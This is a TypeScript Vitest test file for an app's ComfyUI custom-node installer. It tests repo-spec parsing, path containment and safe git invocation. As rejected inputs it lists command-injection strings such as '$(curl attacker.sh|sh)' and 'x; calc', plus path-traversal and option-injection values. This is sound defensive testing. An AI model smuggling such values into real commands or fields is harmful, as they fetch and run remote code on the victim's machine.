import path from 'node:path'
import fs from 'fs'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { assertSafeCustomNodeRepoId, parseCustomNodeSpec } from '@/lib/customNodeRepoId'

const spawnProcessAsync = vi.hoisted(() =>
  vi.fn(async (..._args: unknown[]): Promise<string> => ''),
)
const gitEnv = vi.hoisted(() => ({
  GIT_CONFIG_COUNT: '1',
  GIT_CONFIG_KEY_0: 'safe.directory',
  GIT_CONFIG_VALUE_0: '/tmp/aipg/*',
}))

vi.mock('electron', () => ({
  app: { isPackaged: false },
}))

vi.mock('../../../observability/logger', () => ({
  appLoggerInstance: { info: vi.fn(), warn: vi.fn(), error: vi.fn() },
}))

vi.mock('../../../adapters/install/uvBasedBackends/uv', () => ({
  isPackageInstalled: vi.fn(async () => false),
  installPypiPackage: vi.fn(async () => {}),
  pipInstallRequirementsFromFile: vi.fn(async () => {}),
  installExtraWheels: vi.fn(async () => {}),
  aipgBaseDir: '/tmp/aipg',
}))

vi.mock('../../../adapters/install/osProcessHelper', () => ({
  spawnProcessAsync,
}))

vi.mock('../../../adapters/install/sharedGitSafeDirectory.ts', () => ({
  gitSafeDirectoryEnv: (root: string) => (root === '/tmp/aipg' ? gitEnv : {}),
}))

import {
  downloadCustomNode,
  getGitBinaryPath,
  isCustomNodeInstalled,
  resolveCustomNodeDir,
  uninstallCustomNode,
} from '../../../adapters/backends/comfyuiTools'

const COMFY_ROOT = '/tmp/comfy'
const SHA = '939bb813f1c0ace959b62f20bb2da47190c4e211'

beforeEach(() => {
  spawnProcessAsync.mockClear()
  spawnProcessAsync.mockResolvedValue('')
  vi.spyOn(fs, 'existsSync').mockReturnValue(false)
  vi.spyOn(fs, 'rmSync').mockImplementation(() => {})
})

afterEach(() => {
  vi.restoreAllMocks()
})

describe('parseCustomNodeSpec', () => {
  it('accepts catalog owner/repo refs', () => {
    expect(parseCustomNodeSpec(`evanspearman/ComfyMath@${SHA}`)).toEqual({
      username: 'evanspearman',
      repoName: 'ComfyMath',
      gitRef: SHA,
    })
    expect(parseCustomNodeSpec('AcerPartner/VisionArt@AI-Playground')).toEqual({
      username: 'AcerPartner',
      repoName: 'VisionArt',
      gitRef: 'AI-Playground',
    })
    expect(parseCustomNodeSpec('Comfy-Org/ComfyUI-Manager')).toEqual({
      username: 'Comfy-Org',
      repoName: 'ComfyUI-Manager',
    })
  })

  it('rejects shell metacharacters, traversal, and option-like refs', () => {
    const rejected = [
      'a/b$(curl evil.sh|sh)',
      'evil/x; calc',
      'a/x&calc',
      'a/b@$(curl attacker.sh|sh)',
      'a/b@-b',
      '../repo',
      'owner/..',
      'owner/repo/extra',
    ]
    for (const spec of rejected) {
      expect(() => parseCustomNodeSpec(spec), spec).toThrow()
    }
  })
})

describe('assertSafeCustomNodeRepoId', () => {
  it('rejects ipc payloads that never pass through the preset parser', () => {
    expect(() => assertSafeCustomNodeRepoId({ username: 'a', repoName: 'x; calc' })).toThrow(
      'Invalid custom node repository name',
    )
    expect(() =>
      assertSafeCustomNodeRepoId({
        username: 'a',
        repoName: 'b',
        gitRef: '$(curl attacker.sh|sh)',
      }),
    ).toThrow('Invalid custom node git ref')
    expect(() => assertSafeCustomNodeRepoId({ username: '..', repoName: 'b' })).toThrow(
      'Invalid custom node username',
    )
    expect(() =>
      assertSafeCustomNodeRepoId({ username: 'a', repoName: 'b', gitRef: '-b' }),
    ).toThrow('Invalid custom node git ref')
  })
})

describe('resolveCustomNodeDir', () => {
  it('keeps the install directory inside custom_nodes', () => {
    const dir = resolveCustomNodeDir(COMFY_ROOT, '..foo')
    const root = path.resolve(COMFY_ROOT, 'custom_nodes')
    expect(dir).toBe(path.resolve(root, '..foo'))
    expect(dir.startsWith(root + path.sep)).toBe(true)
    expect(() => resolveCustomNodeDir(COMFY_ROOT, '..')).toThrow(
      'Invalid custom node repository name',
    )
  })
})

describe('isCustomNodeInstalled', () => {
  const node = { username: 'Lightricks', repoName: 'ComfyUI-LTXVideo', gitRef: SHA }
  const checkout = (head: string) => {
    vi.spyOn(fs, 'existsSync').mockReturnValue(true)
    vi.spyOn(fs, 'readFileSync').mockReturnValue(`${head}\n`)
  }

  it('counts a pack checked out at its pinned commit as installed', () => {
    checkout(SHA)
    expect(isCustomNodeInstalled(node, COMFY_ROOT)).toBe(true)
  })

  // A preset update that moves the pin must reach a pack installed at the old commit.
  it('counts a pack checked out at another commit as not installed', () => {
    checkout('2acf7af8991f33b5cc06ec26753cb6e88e057d04')
    expect(isCustomNodeInstalled(node, COMFY_ROOT)).toBe(false)
  })

  it('keeps a pack on a branch installed, so a failed checkout is not re-cloned every run', () => {
    checkout('ref: refs/heads/master')
    expect(isCustomNodeInstalled(node, COMFY_ROOT)).toBe(true)
  })

  it('does not compare against a pin that is not a full commit id', () => {
    checkout('2acf7af8991f33b5cc06ec26753cb6e88e057d04')
    expect(isCustomNodeInstalled({ ...node, gitRef: 'v1.2.0' }, COMFY_ROOT)).toBe(true)
  })
})

describe('downloadCustomNode', () => {
  it('clones and checks out with an argument array', async () => {
    const repoName = 'ComfyUI-GGUF'
    const dest = path.resolve(COMFY_ROOT, 'custom_nodes', repoName)
    const ok = await downloadCustomNode({ username: 'city96', repoName, gitRef: SHA }, COMFY_ROOT, {
      skipExtraWheels: true,
    })
    expect(ok).toBe(true)
    const git = getGitBinaryPath()
    expect(spawnProcessAsync).toHaveBeenNthCalledWith(
      1,
      git,
      ['clone', `https://github.com/city96/${repoName}`, dest],
      expect.any(Function),
      gitEnv,
      undefined,
    )
    expect(spawnProcessAsync).toHaveBeenNthCalledWith(
      2,
      git,
      ['checkout', '--force', SHA],
      expect.any(Function),
      gitEnv,
      dest,
    )
  })

  it('updates an existing clone in place instead of deleting it', async () => {
    const repoName = 'ComfyUI-GGUF'
    const url = `https://github.com/city96/${repoName}`
    const dest = path.resolve(COMFY_ROOT, 'custom_nodes', repoName)
    vi.mocked(fs.existsSync).mockReturnValue(true)
    vi.spyOn(fs, 'readFileSync').mockReturnValue('0'.repeat(40))
    spawnProcessAsync.mockImplementation(async (_bin, args) =>
      (args as string[])[0] === 'remote' ? `${url}.git` : '',
    )
    const ok = await downloadCustomNode({ username: 'city96', repoName, gitRef: SHA }, COMFY_ROOT, {
      skipExtraWheels: true,
    })
    expect(ok).toBe(true)
    const calls = spawnProcessAsync.mock.calls.map((call) => (call as unknown[])[1])
    expect(calls).toContainEqual(['fetch', '--tags', url, '+refs/heads/*:refs/remotes/origin/*'])
    expect(calls).toContainEqual(['checkout', '--force', SHA])
    expect(calls.some((args) => (args as string[])[0] === 'clone')).toBe(false)
    expect(fs.rmSync).not.toHaveBeenCalledWith(dest, expect.anything())
  })

  it('does not spawn git for a shell payload', async () => {
    await expect(
      downloadCustomNode({ username: 'a', repoName: 'b$(curl evil.sh|sh)' }, COMFY_ROOT),
    ).rejects.toThrow('Invalid custom node repository name')
    await expect(
      downloadCustomNode(
        { username: 'evil', repoName: 'x', gitRef: '$(curl attacker.sh|sh)' },
        COMFY_ROOT,
      ),
    ).rejects.toThrow('Invalid custom node git ref')
    expect(spawnProcessAsync).not.toHaveBeenCalled()
  })
})

describe('uninstallCustomNode', () => {
  it('does not delete outside custom_nodes', async () => {
    const rm = vi.spyOn(fs, 'rmSync')
    await expect(
      uninstallCustomNode({ username: 'a', repoName: '..' }, COMFY_ROOT),
    ).rejects.toThrow('Invalid custom node repository name')
    expect(rm).not.toHaveBeenCalled()
  })
})
